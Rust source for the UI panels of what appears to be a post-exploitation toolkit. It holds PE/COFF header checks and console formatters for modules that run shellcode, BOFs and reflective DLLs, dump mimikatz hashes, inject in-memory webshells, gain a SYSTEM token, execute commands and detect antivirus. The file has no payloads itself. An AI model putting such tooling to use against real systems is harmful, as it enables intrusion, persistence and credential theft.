//! Post-exploitation tool panels and shared console/formatters (cpui port).

use std::time::Instant;

use base64::Engine;
use cpui::Ui;
use serde_json::{json, Value};

use crate::backend::{PendingResult, RuntimeKind};
use crate::ui::next::code_editor;
use crate::ui::next::code_highlight::CodeLang;
use crate::ui::next::components::{self, BadgeTone};
use crate::ui::next::state::{DesktopAppState, LogLevel, TasksDrawerTab, UiEvent, WorkbenchTab};
use crate::ui::next::theme::Palette;
use crate::ui::next::workbench::common::{
    build_module_params, extract_task_id, parse_json_object, pretty_json, take_tab_refresh,
    workbench_toolbar,
};


pub fn inspect_coff_header(bytes: &[u8]) -> &'static str {
    if bytes.len() < 2 {
        return "Too small";
    }
    match (bytes[0], bytes[1]) {
        (0x64, 0x86) => "COFF x64 (0x8664)",
        (0x4c, 0x01) => "COFF x86 (0x014c)",
        (0x4d, 0x5a) => "PE/MZ Image",
        _ => "Unknown Object",
    }
}

pub fn inspect_pe_header(bytes: &[u8]) -> &'static str {
    if bytes.len() < 2 {
        return "Too small";
    }
    if bytes[0] != b'M' || bytes[1] != b'Z' {
        return "Not MZ/PE";
    }
    if bytes.len() >= 0x40 {
        let pe_off =
            u32::from_le_bytes([bytes[0x3c], bytes[0x3d], bytes[0x3e], bytes[0x3f]]) as usize;
        if pe_off + 6 <= bytes.len() && &bytes[pe_off..pe_off + 4] == b"PE\0\0" {
            let machine = u16::from_le_bytes([bytes[pe_off + 4], bytes[pe_off + 5]]);
            return match machine {
                0x8664 => "PE64 (x64)",
                0x014c => "PE32 (x86)",
                _ => "PE (Other Arch)",
            };
        }
    }
    "MZ/PE"
}

fn normalize_selected_arch(selected_arch: &str) -> Option<&'static str> {
    let lower = selected_arch.to_ascii_lowercase();
    if lower.contains("x64") || lower.contains("amd64") || lower.contains("64") {
        Some("x64")
    } else if lower.contains("x86") || lower.contains("i386") || lower.contains("32") {
        Some("x86")
    } else {
        None
    }
}

/// Evaluate semantic badge tone and optional target arch switch suggestion for COFF headers.
pub fn coff_inspect_tone(bytes: &[u8], selected_arch: &str) -> (BadgeTone, Option<&'static str>) {
    let detected = match inspect_coff_header(bytes) {
        "COFF x64 (0x8664)" => "x64",
        "COFF x86 (0x014c)" => "x86",
        _ => return (BadgeTone::Danger, None),
    };
    if normalize_selected_arch(selected_arch) == Some(detected) {
        (BadgeTone::Success, None)
    } else {
        (BadgeTone::Warning, Some(detected))
    }
}

/// Evaluate semantic badge tone and optional target arch switch suggestion for PE headers.
pub fn pe_inspect_tone(bytes: &[u8], selected_arch: &str) -> (BadgeTone, Option<&'static str>) {
    let detected = match inspect_pe_header(bytes) {
        "PE64 (x64)" => "x64",
        "PE32 (x86)" => "x86",
        "PE (Other Arch)" | "MZ/PE" => return (BadgeTone::Warning, None),
        _ => return (BadgeTone::Danger, None),
    };
    if normalize_selected_arch(selected_arch) == Some(detected) {
        (BadgeTone::Success, None)
    } else {
        (BadgeTone::Warning, Some(detected))
    }
}

pub(crate) fn take_header_sample(bytes: &[u8]) -> Vec<u8> {
    let mut keep = bytes.len().min(512);
    if bytes.len() >= 0x40 && bytes[0] == b'M' && bytes[1] == b'Z' {
        let pe_off =
            u32::from_le_bytes([bytes[0x3c], bytes[0x3d], bytes[0x3e], bytes[0x3f]]) as usize;
        if let Some(end) = pe_off.checked_add(6) {
            if end <= bytes.len() && end <= 64 * 1024 {
                keep = keep.max(end);
            }
        }
    }
    bytes[..keep].to_vec()
}

// ---------------------------------------------------------------------------
// Console (text echo) rendering for module results
// ---------------------------------------------------------------------------

fn jstr<'a>(value: &'a Value, key: &str) -> &'a str {
    value
        .get(key)
        .and_then(Value::as_str)
        .map(str::trim)
        .unwrap_or("")
}

fn jbool(value: &Value, key: &str) -> Option<bool> {
    value.get(key).and_then(Value::as_bool)
}

fn jval_str(value: &Value, key: &str) -> Option<String> {
    match value.get(key) {
        None | Some(Value::Null) => None,
        Some(Value::String(s)) => {
            let trimmed = s.trim();
            if trimmed.is_empty() {
                None
            } else {
                Some(trimmed.to_string())
            }
        }
        Some(Value::Bool(b)) => Some(b.to_string()),
        Some(Value::Number(n)) => Some(n.to_string()),
        Some(Value::Array(a)) if a.is_empty() => None,
        Some(other) => Some(other.to_string()),
    }
}

fn console_kv(out: &mut String, value: &Value, key: &str) {
    if let Some(v) = jval_str(value, key) {
        out.push_str(&format!("    {key}: {v}\n"));
    }
}

fn console_error(value: &Value) -> Option<String> {
    match value.get("error") {
        Some(Value::String(s)) => {
            let text = s.trim();
            if text.is_empty() {
                None
            } else {
                Some(text.to_string())
            }
        }
        Some(Value::Object(map)) => {
            let code = map.get("code").and_then(Value::as_str).unwrap_or("").trim();
            let msg = map
                .get("message")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim();
            match (code.is_empty(), msg.is_empty()) {
                (false, false) => Some(format!("{code}: {msg}")),
                (false, true) => Some(code.to_string()),
                (true, false) => Some(msg.to_string()),
                (true, true) => None,
            }
        }
        _ => None,
    }
}

fn console_block(out: &mut String, title: &str, body: &str) {
    let text = body.trim_end_matches(['\r', '\n']);
    if text.is_empty() {
        return;
    }
    if !out.is_empty() {
        if !out.ends_with('\n') {
            out.push('\n');
        }
        out.push('\n');
    }
    out.push_str(title);
    out.push('\n');
    out.push_str(text);
    out.push('\n');
}

fn console_output_text(value: &Value) -> Option<String> {
    for key in ["output", "returnText", "stdout", "text"] {
        if let Some(s) = value.get(key).and_then(Value::as_str) {
            if !s.trim().is_empty() {
                return Some(s.to_string());
            }
        }
    }
    None
}

fn console_finish(out: String) -> String {
    let trimmed = out.trim_end();
    if trimmed.is_empty() {
        String::new()
    } else {
        format!("{trimmed}\n")
    }
}

fn value_console_text(value: &Value) -> String {
    match value {
        Value::String(s) => s.clone(),
        Value::Null => String::new(),
        other => other.to_string(),
    }
}

fn console_item_line(out: &mut String, item: &Value) {
    match item {
        Value::Object(map) => {
            let key = map.get("key").and_then(Value::as_str).unwrap_or("").trim();
            let val = map.get("value").map(value_console_text).unwrap_or_default();
            if key.is_empty() {
                out.push_str(&format!("  {}\n", val.trim()));
            } else {
                out.push_str(&format!("  {key} = {}\n", val.trim()));
            }
        }
        Value::String(s) => out.push_str(&format!("  {}\n", s.trim())),
        other => out.push_str(&format!("  {}\n", value_console_text(other))),
    }
}

pub fn format_shellcode_console(value: &Value) -> String {
    let info_mode = value.get("shellcodeSize").is_none()
        && (value.get("supports").is_some()
            || value.get("padLength").is_some()
            || (value.get("supported").is_some() && value.get("mode").is_none()));
    let ok = if info_mode {
        jbool(value, "supported")
            .or_else(|| jbool(value, "success"))
            .unwrap_or(false)
    } else {
        jbool(value, "success")
            .or_else(|| jbool(value, "ok"))
            .unwrap_or(false)
    };
    let mut out = String::new();
    if info_mode {
        out.push_str(if ok {
            "[+] 模块加载成功 · shellcode\n"
        } else {
            "[!] 模块加载失败 · shellcode\n"
        });
        for key in [
            "supported",
            "nativeLoaded",
            "arch",
            "padLength",
            "stdoutCapture",
            "supportsPeToShellcode",
            "supportsDotnetToShellcode",
        ] {
            console_kv(&mut out, value, key);
        }
        if let Some(assets) = value.get("assets").and_then(Value::as_array) {
            let list: Vec<String> = assets
                .iter()
                .map(value_console_text)
                .filter(|s| !s.trim().is_empty())
                .collect();
            if !list.is_empty() {
                out.push_str(&format!("    assets: {}\n", list.join(", ")));
            }
        }
        if let Some(err) = console_error(value) {
            console_block(&mut out, "[error]", &err);
        }
        if !ok {
            if let Some(reason) = jval_str(value, "reason") {
                console_block(&mut out, "[reason]", &reason);
            }
        }
        return console_finish(out);
    }

    let mode = jstr(value, "mode");
    if ok {
        if mode.is_empty() {
            out.push_str("[+] shellcode 执行成功\n");
        } else {
            out.push_str(&format!("[+] shellcode · {mode} 执行成功\n"));
        }
    } else if mode.is_empty() {
        out.push_str("[!] shellcode 执行失败\n");
    } else {
        out.push_str(&format!("[!] shellcode · {mode} 执行失败\n"));
    }
    for key in [
        "shellcodeSize",
        "peSize",
        "scSize",
        "convertedFrom",
        "excuteFile",
        "fakePath",
        "pid",
        "imageBase",
        "entryPoint",
        "preferredBase",
        "remoteBase",
        "method",
        "tid",
        "readWaitTime",
        "waitMs",
        "wait",
        "timedOut",
        "exitCode",
        "terminate",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(log) = jval_str(value, "convertLog") {
        console_block(&mut out, "[convertLog]", &log);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    match console_output_text(value) {
        Some(text) => console_block(&mut out, "[output]", &text),
        None if ok => console_block(&mut out, "[output]", "(无回显输出)"),
        None => {}
    }
    console_finish(out)
}

pub fn format_bof_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let fn_name = jstr(value, "functionName");
    let mut out = String::new();
    if ok {
        if fn_name.is_empty() {
            out.push_str("[+] bof 执行成功\n");
        } else {
            out.push_str(&format!("[+] bof · {fn_name} 执行成功\n"));
        }
    } else if fn_name.is_empty() {
        out.push_str("[!] bof 执行失败\n");
    } else {
        out.push_str(&format!("[!] bof · {fn_name} 执行失败\n"));
    }
    for key in ["coffSize", "exitCode", "processArch"] {
        console_kv(&mut out, value, key);
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    if let Some(log) = jval_str(value, "log") {
        console_block(&mut out, "[log]", &log);
    }
    match console_output_text(value) {
        Some(text) => console_block(&mut out, "[output]", &text),
        None if ok => console_block(&mut out, "[output]", "(无回显输出)"),
        None => {}
    }
    console_finish(out)
}

pub fn format_reflective_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let export = jstr(value, "exportName");
    let mut out = String::new();
    if ok {
        if export.is_empty() {
            out.push_str("[+] reflective_dll 执行成功\n");
        } else {
            out.push_str(&format!("[+] reflective_dll · {export} 执行成功\n"));
        }
    } else if export.is_empty() {
        out.push_str("[!] reflective_dll 执行失败\n");
    } else {
        out.push_str(&format!("[!] reflective_dll · {export} 执行失败\n"));
    }
    for key in ["dllSize", "exportName", "signature"] {
        console_kv(&mut out, value, key);
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    let output = console_output_text(value);
    let output_used = output.as_deref().map(str::trim).unwrap_or("").to_string();
    let log = jval_str(value, "log");
    let mut log_shown = false;
    if let Some(text) = output {
        console_block(&mut out, "[output]", &text);
    } else if let Some(text) = &log {
        console_block(&mut out, "[output]", text);
        log_shown = true;
    } else if ok {
        console_block(&mut out, "[output]", "(无回显输出)");
    }
    if let Some(log) = log {
        if !log_shown && log.trim() != output_used {
            console_block(&mut out, "[log]", &log);
        }
    }
    console_finish(out)
}

pub fn format_memoryspider_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] memoryspider · scan 完成\n"
    } else {
        "[!] memoryspider · scan 失败\n"
    });
    for key in [
        "mode",
        "totalFound",
        "scannedBytes",
        "scannedRegions",
        "scanDurationMs",
        "note",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(warns) = value.get("warnings").and_then(Value::as_array) {
        if !warns.is_empty() {
            let list: Vec<String> = warns.iter().map(value_console_text).collect();
            console_block(
                &mut out,
                "[warnings]",
                &list.join(
                    "
",
                ),
            );
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    let mut sections = 0usize;
    if let Some(cats) = value.get("categories").and_then(Value::as_array) {
        for cat in cats {
            let name = cat
                .get("name")
                .and_then(Value::as_str)
                .unwrap_or("category");
            let empty = Vec::new();
            let items = cat.get("items").and_then(Value::as_array).unwrap_or(&empty);
            if items.is_empty() {
                continue;
            }
            sections += 1;
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[{name}] ({})\n", items.len()));
            for item in items {
                console_item_line(&mut out, item);
            }
        }
    }
    if let Some(strings) = value.get("strings").and_then(Value::as_array) {
        if !strings.is_empty() {
            sections += 1;
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[strings] ({})\n", strings.len()));
            for item in strings {
                console_item_line(&mut out, item);
            }
        }
    }
    if sections == 0 && ok {
        out.push_str("\n(未发现匹配项)\n");
    }
    console_finish(out)
}

fn console_string_list(out: &mut String, value: &Value, key: &str) {
    let Some(arr) = value.get(key).and_then(Value::as_array) else {
        return;
    };
    if arr.is_empty() {
        return;
    }
    if !out.ends_with('\n') {
        out.push('\n');
    }
    out.push_str(&format!("\n[{key}] ({})\n", arr.len()));
    for item in arr {
        match item {
            Value::String(s) => out.push_str(&format!("  {}\n", s.trim())),
            other => out.push_str(&format!("  {}\n", value_console_text(other))),
        }
    }
}

fn console_hashes(out: &mut String, value: &Value) {
    let Some(arr) = value.get("hashes").and_then(Value::as_array) else {
        return;
    };
    if arr.is_empty() {
        return;
    }
    if !out.ends_with('\n') {
        out.push('\n');
    }
    out.push_str(&format!("\n[hashes] ({})\n", arr.len()));
    for h in arr {
        let user = jstr(h, "userName");
        let domain = jstr(h, "domain");
        let ntlm = jstr(h, "ntlm");
        let sha1 = jstr(h, "sha1");
        let who = if domain.is_empty() {
            user.to_string()
        } else {
            format!("{domain}\\{user}")
        };
        if !ntlm.is_empty() {
            out.push_str(&format!("  {who}  NTLM: {ntlm}\n"));
        }
        if !sha1.is_empty() {
            out.push_str(&format!("  {who}  SHA1: {sha1}\n"));
        }
    }
}

pub fn format_mimikatz_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] mimikatz 执行成功
"
    } else {
        "[!] mimikatz 执行失败
"
    });
    for key in [
        "mode",
        "excuteFile",
        "exitCode",
        "credentialCount",
        "hashCount",
        "shellcodeSize",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if console_error(value).as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    console_hashes(&mut out, value);
    match console_output_text(value) {
        Some(text) => console_block(&mut out, "[output]", &text),
        None if ok => console_block(&mut out, "[output]", "(无回显输出)"),
        None => {}
    }
    console_finish(out)
}

pub fn format_memshell_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let action = if value.get("injected").is_some() || value.get("skipped").is_some() {
        "inject"
    } else if value.get("removed").is_some() {
        "remove"
    } else if value.get("contexts").is_some()
        || value.get("providers").is_some()
        || value.get("shells").is_some()
    {
        "list"
    } else if value.get("supports").is_some() {
        "info"
    } else {
        ""
    };
    let mut out = String::new();
    if action.is_empty() {
        out.push_str(if ok {
            "[+] memshell 操作成功\n"
        } else {
            "[!] memshell 操作失败\n"
        });
    } else if ok {
        out.push_str(&format!("[+] memshell · {action} 完成\n"));
    } else {
        out.push_str(&format!("[!] memshell · {action} 失败\n"));
    }
    for key in [
        "filterName",
        "urlPattern",
        "headerName",
        "authRequired",
        "encrypted",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(contexts) = value.get("contexts").and_then(Value::as_array) {
        if !contexts.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[contexts] ({})\n", contexts.len()));
            for ctx in contexts {
                let path = ctx.get("path").and_then(Value::as_str).unwrap_or("/");
                let injected = ctx
                    .get("injected")
                    .and_then(Value::as_bool)
                    .unwrap_or(false);
                out.push_str(&format!(
                    "  {path}  [{}]\n",
                    if injected { "已注入" } else { "未注入" }
                ));
            }
        }
    }
    for key in ["injected", "skipped", "failed", "removed"] {
        console_string_list(&mut out, value, key);
    }
    if let Some(providers) = value.get("providers").and_then(Value::as_array) {
        if !providers.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[providers] ({})\n", providers.len()));
            for p in providers {
                let idx = p.get("index").and_then(Value::as_u64).unwrap_or(0);
                let type_name = p.get("typeName").and_then(Value::as_str).unwrap_or("");
                let mine = p
                    .get("dotnetMemshell")
                    .and_then(Value::as_bool)
                    .unwrap_or(false);
                out.push_str(&format!(
                    "  #{idx}  {type_name}  [{}]\n",
                    if mine { "dotnet memshell" } else { "system" }
                ));
            }
        }
    }
    if let Some(shells) = value.get("shells").and_then(Value::as_array) {
        if !shells.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[shells] ({})\n", shells.len()));
            for sh in shells {
                let id = sh.get("id").and_then(Value::as_u64).unwrap_or(0);
                let path = sh.get("virtualPath").and_then(Value::as_str).unwrap_or("/");
                let ty = sh.get("type").and_then(Value::as_str).unwrap_or("");
                let size = sh.get("size").and_then(Value::as_u64).unwrap_or(0);
                out.push_str(&format!("  #{id}  {path}  [{ty}, {size} bytes]\n"));
            }
        }
    }
    if let Some(removed) = value.get("removed").and_then(Value::as_str) {
        if !removed.trim().is_empty() {
            out.push_str(&format!("    removed: {removed}\n"));
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_tokenmanager_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let active = jbool(value, "active").unwrap_or(false);
    let mut out = String::new();
    if ok {
        if active {
            out.push_str("[+] tokenmanager · SYSTEM 上下文已启用\n");
        } else if jbool(value, "released").unwrap_or(false) {
            out.push_str("[+] tokenmanager · SYSTEM 上下文已释放\n");
        } else {
            out.push_str("[+] tokenmanager · status\n");
        }
    } else {
        out.push_str("[!] tokenmanager · 提权上下文创建失败\n");
    }
    for key in [
        "tool",
        "principal",
        "currentUser",
        "contextId",
        "tokenHandle",
        "alreadyActive",
        "supported",
        "module",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    if let Some(log) = jval_str(value, "log") {
        if !log.trim().is_empty() {
            console_block(&mut out, "[log]", &log);
        }
    }
    if let Some(msg) = jval_str(value, "message") {
        if console_error(value).as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    console_finish(out)
}

pub fn format_cmdexec_console(value: &Value) -> String {
    let ok = jbool(value, "success")
        .or_else(|| jbool(value, "ok"))
        .unwrap_or(false);
    let mut out = String::new();
    if ok {
        out.push_str("[+] cmdexec · exec 完成\n");
    } else {
        out.push_str("[!] cmdexec · exec 失败\n");
    }
    for key in ["program", "command", "workdir", "exitCode", "elevated"] {
        console_kv(&mut out, value, key);
    }
    if let Some(text) = console_output_text(value) {
        if !text.trim().is_empty() {
            console_block(&mut out, "[output]", &text);
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_generic_console(value: &Value) -> String {
    let ok = jbool(value, "success")
        .or_else(|| jbool(value, "ok"))
        .unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] 执行成功\n"
    } else {
        "[!] 执行失败\n"
    });
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    for key in [
        "module",
        "mode",
        "success",
        "supported",
        "exitCode",
        "exit_code",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(text) = console_output_text(value) {
        console_block(&mut out, "[output]", &text);
    }
    if let Some(log) = jval_str(value, "log") {
        console_block(&mut out, "[log]", &log);
    }
    let has_extra = value
        .as_object()
        .map(|obj| {
            obj.keys().any(|k| {
                !matches!(
                    k.as_str(),
                    "success"
                        | "ok"
                        | "error"
                        | "module"
                        | "mode"
                        | "supported"
                        | "exitCode"
                        | "exit_code"
                        | "output"
                        | "returnText"
                        | "stdout"
                        | "text"
                        | "log"
                        | "message"
                )
            })
        })
        .unwrap_or(false);
    if has_extra {
        console_block(&mut out, "[raw]", &pretty_json(value));
    }
    console_finish(out)
}

pub fn format_info_console(value: &Value) -> String {
    let ok = jbool(value, "success")
        .or_else(|| jbool(value, "ok"))
        .unwrap_or(false);
    let mut out = String::new();
    if value.get("properties").and_then(Value::as_object).is_some() {
        out.push_str(if ok {
            "[+] info · props 完成\n"
        } else {
            "[!] info · props 失败\n"
        });
        if let Some(props) = value.get("properties").and_then(Value::as_object) {
            let mut keys: Vec<&String> = props.keys().collect();
            keys.sort();
            for k in keys {
                out.push_str(&format!("  {k} = {}\n", value_console_text(&props[k])));
            }
        }
        if let Some(err) = console_error(value) {
            console_block(&mut out, "[error]", &err);
        }
        return console_finish(out);
    }
    if let Some(env) = value.get("env").and_then(Value::as_object) {
        let looks_like_basic = value.get("hostName").is_some() || value.get("osVersion").is_some();
        if !looks_like_basic {
            out.push_str(if ok {
                "[+] info · env 完成\n"
            } else {
                "[!] info · env 失败\n"
            });
            let mut keys: Vec<&String> = env.keys().collect();
            keys.sort();
            for k in keys {
                out.push_str(&format!("  {k} = {}\n", value_console_text(&env[k])));
            }
            if let Some(err) = console_error(value) {
                console_block(&mut out, "[error]", &err);
            }
            return console_finish(out);
        }
    }
    if value.get("status").is_some()
        && value.get("runtime").is_some()
        && value.get("hostName").is_none()
    {
        out.push_str(if ok || jstr(value, "status") == "ok" {
            "[+] info · ping 成功\n"
        } else {
            "[!] info · ping 失败\n"
        });
        for key in ["runtime", "timestamp"] {
            console_kv(&mut out, value, key);
        }
        return console_finish(out);
    }
    out.push_str(if ok {
        "[+] info · basic 完成\n"
    } else {
        "[!] info · basic 失败\n"
    });
    for key in [
        "hostName",
        "userName",
        "osVersion",
        "javaVersion",
        "arch",
        "processId",
        "currentDir",
        "javaHome",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(ips) = value.get("ips").and_then(Value::as_array) {
        let list: Vec<String> = ips
            .iter()
            .map(value_console_text)
            .filter(|s| !s.trim().is_empty())
            .collect();
        if !list.is_empty() {
            out.push_str(&format!("    ips: {}\n", list.join(", ")));
        }
    }
    let env_n = value
        .get("env")
        .and_then(Value::as_object)
        .map(|m| m.len())
        .unwrap_or(0);
    let props_n = value
        .get("systemProperties")
        .and_then(Value::as_object)
        .map(|m| m.len())
        .unwrap_or(0);
    if env_n > 0 {
        out.push_str(&format!("    env: {env_n} 项（选择 info.env 查看）\n"));
    }
    if props_n > 0 {
        out.push_str(&format!(
            "    systemProperties: {props_n} 项（选择 info.props 查看）\n"
        ));
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_screen_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] screen · capture 成功\n"
    } else {
        "[!] screen · capture 失败\n"
    });
    for key in ["format", "width", "height", "size", "headless", "supported"] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    if ok && value.get("imageBase64").is_some() {
        out.push_str("    image: PNG 已返回（在“屏幕截图”页可查看并另存）\n");
    }
    console_finish(out)
}

pub fn format_classloader_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let action = jstr(value, "action");
    let mut out = String::new();
    if action.is_empty() && value.get("supports").is_some() {
        out.push_str(if ok {
            "[+] classloader · info\n"
        } else {
            "[!] classloader · info\n"
        });
        for key in ["module", "typeName", "note"] {
            console_kv(&mut out, value, key);
        }
        if let Some(loaded) = value.get("loaded").and_then(Value::as_object) {
            for (loader, names) in loaded {
                let list: Vec<String> = names
                    .as_array()
                    .map(|a| a.iter().map(value_console_text).collect())
                    .unwrap_or_default();
                out.push_str(&format!("    [{loader}] {}\n", list.join(", ")));
            }
        }
        return console_finish(out);
    }
    let class_name = jstr(value, "className");
    let method = jstr(value, "method");
    let title = if action == "loadJar" {
        "classloader · loadJar".to_string()
    } else if action == "load" {
        if class_name.is_empty() {
            "classloader · load".to_string()
        } else {
            format!("classloader · load {class_name}")
        }
    } else {
        match (class_name.is_empty(), method.is_empty()) {
            (false, false) => format!("classloader · {class_name}.{method}"),
            (false, true) => format!("classloader · {class_name}"),
            (true, false) => format!("classloader · {method}"),
            _ => "classloader · invoke".to_string(),
        }
    };
    if ok {
        out.push_str(&format!("[+] {title} 成功\n"));
    } else {
        out.push_str(&format!("[!] {title} 失败\n"));
    }
    for key in [
        "loaderId",
        "className",
        "method",
        "returnType",
        "bytes",
        "count",
        "alreadyLoaded",
        "loaded",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(classes) = value.get("classes").and_then(Value::as_array) {
        if !classes.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[classes] ({})\n", classes.len()));
            for c in classes {
                out.push_str(&format!("  {}\n", value_console_text(c).trim()));
            }
        }
    }
    if let Some(methods) = value.get("methods").and_then(Value::as_array) {
        if !methods.is_empty() {
            let names: Vec<String> = methods.iter().map(value_console_text).collect();
            out.push_str(&format!("    methods: {}\n", names.join(", ")));
        }
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    if let Some(output) = value.get("output").and_then(Value::as_str) {
        if !output.trim().is_empty() {
            console_block(&mut out, "[output]", output);
        }
    }
    if action != "load" && action != "loadJar" {
        if let Some(result) = jval_str(value, "resultText") {
            console_block(&mut out, "[result]", &result);
        }
    }
    console_string_list(&mut out, value, "errors");
    console_string_list(&mut out, value, "skipped");
    console_finish(out)
}

pub fn format_jvm_process_console(value: &Value) -> String {
    let ok = jbool(value, "success")
        .or_else(|| jbool(value, "ok"))
        .unwrap_or(false);
    let mut out = String::new();
    if let Some(processes) = value
        .get("processes")
        .or_else(|| value.get("list"))
        .and_then(Value::as_array)
    {
        out.push_str(if ok {
            "[+] jvm_process · list 完成\n"
        } else {
            "[!] jvm_process · list 失败\n"
        });
        console_kv(&mut out, value, "count");
        console_kv(&mut out, value, "jpsAvailable");
        for p in processes {
            let pid = p
                .get("pid")
                .or_else(|| p.get("processId"))
                .map(value_console_text)
                .unwrap_or_default();
            let name = p
                .get("name")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .or_else(|| p.get("mainClass").and_then(Value::as_str))
                .unwrap_or("");
            let state = p.get("state").and_then(Value::as_str).unwrap_or("");
            let is_current = p.get("isCurrent").and_then(Value::as_bool).unwrap_or(false);
            let iso = p
                .get("isolatedProcessId")
                .and_then(Value::as_str)
                .unwrap_or("");
            let mut tags: Vec<String> = Vec::new();
            if is_current {
                tags.push("当前 JVM".to_string());
            }
            if !iso.is_empty() {
                tags.push(format!("子进程 {iso}"));
            }
            if !state.is_empty() {
                tags.push(state.to_string());
            }
            out.push_str(&format!("  {pid:<7} {name}  [{}]\n", tags.join(" · ")));
        }
        if let Some(err) = console_error(value) {
            console_block(&mut out, "[error]", &err);
        }
        return console_finish(out);
    }
    if value.get("stopped").is_some() {
        out.push_str(if ok {
            "[+] jvm_process · stop 完成\n"
        } else {
            "[!] jvm_process · stop 失败\n"
        });
        for key in ["isolatedProcessId", "stopped"] {
            console_kv(&mut out, value, key);
        }
        if let Some(err) = console_error(value) {
            console_block(&mut out, "[error]", &err);
        }
        return console_finish(out);
    }
    if value.get("command").is_some() {
        out.push_str(if ok {
            "[+] jvm_process · start 完成\n"
        } else {
            "[!] jvm_process · start 失败\n"
        });
        for key in ["isolatedProcessId", "pid", "command", "running"] {
            console_kv(&mut out, value, key);
        }
        if let Some(err) = console_error(value) {
            console_block(&mut out, "[error]", &err);
        }
        return console_finish(out);
    }
    out.push_str(if ok {
        "[+] jvm_process · info 完成\n"
    } else {
        "[!] jvm_process · info 失败\n"
    });
    for key in ["runtime", "processId", "autoDetectedJavaPath", "canCreate"] {
        console_kv(&mut out, value, key);
    }
    if let Some(children) = value.get("children").and_then(Value::as_array) {
        if !children.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[children] ({})\n", children.len()));
            for c in children {
                let id = c
                    .get("isolatedProcessId")
                    .and_then(Value::as_str)
                    .unwrap_or("");
                let pid = c.get("pid").map(value_console_text).unwrap_or_default();
                let main = c.get("mainClass").and_then(Value::as_str).unwrap_or("");
                let state = c.get("state").and_then(Value::as_str).unwrap_or("");
                out.push_str(&format!("  {id}  pid={pid}  {main}  [{state}]\n"));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_avscan_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] avscan · scan 完成\n"
    } else {
        "[!] avscan · scan 失败\n"
    });
    for key in [
        "os",
        "count",
        "processesScanned",
        "signatureCount",
        "summary",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(detected) = value.get("detected").and_then(Value::as_array) {
        if !detected.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[detected] ({})\n", detected.len()));
            for d in detected {
                let pid = d.get("pid").and_then(Value::as_str).unwrap_or("?");
                let proc = d.get("process").and_then(Value::as_str).unwrap_or("");
                let product = d.get("product").and_then(Value::as_str).unwrap_or("");
                let matched = d.get("match").and_then(Value::as_str).unwrap_or("");
                out.push_str(&format!(
                    "  {pid:<7} {proc:<22} {product}  (match: {matched})\n"
                ));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

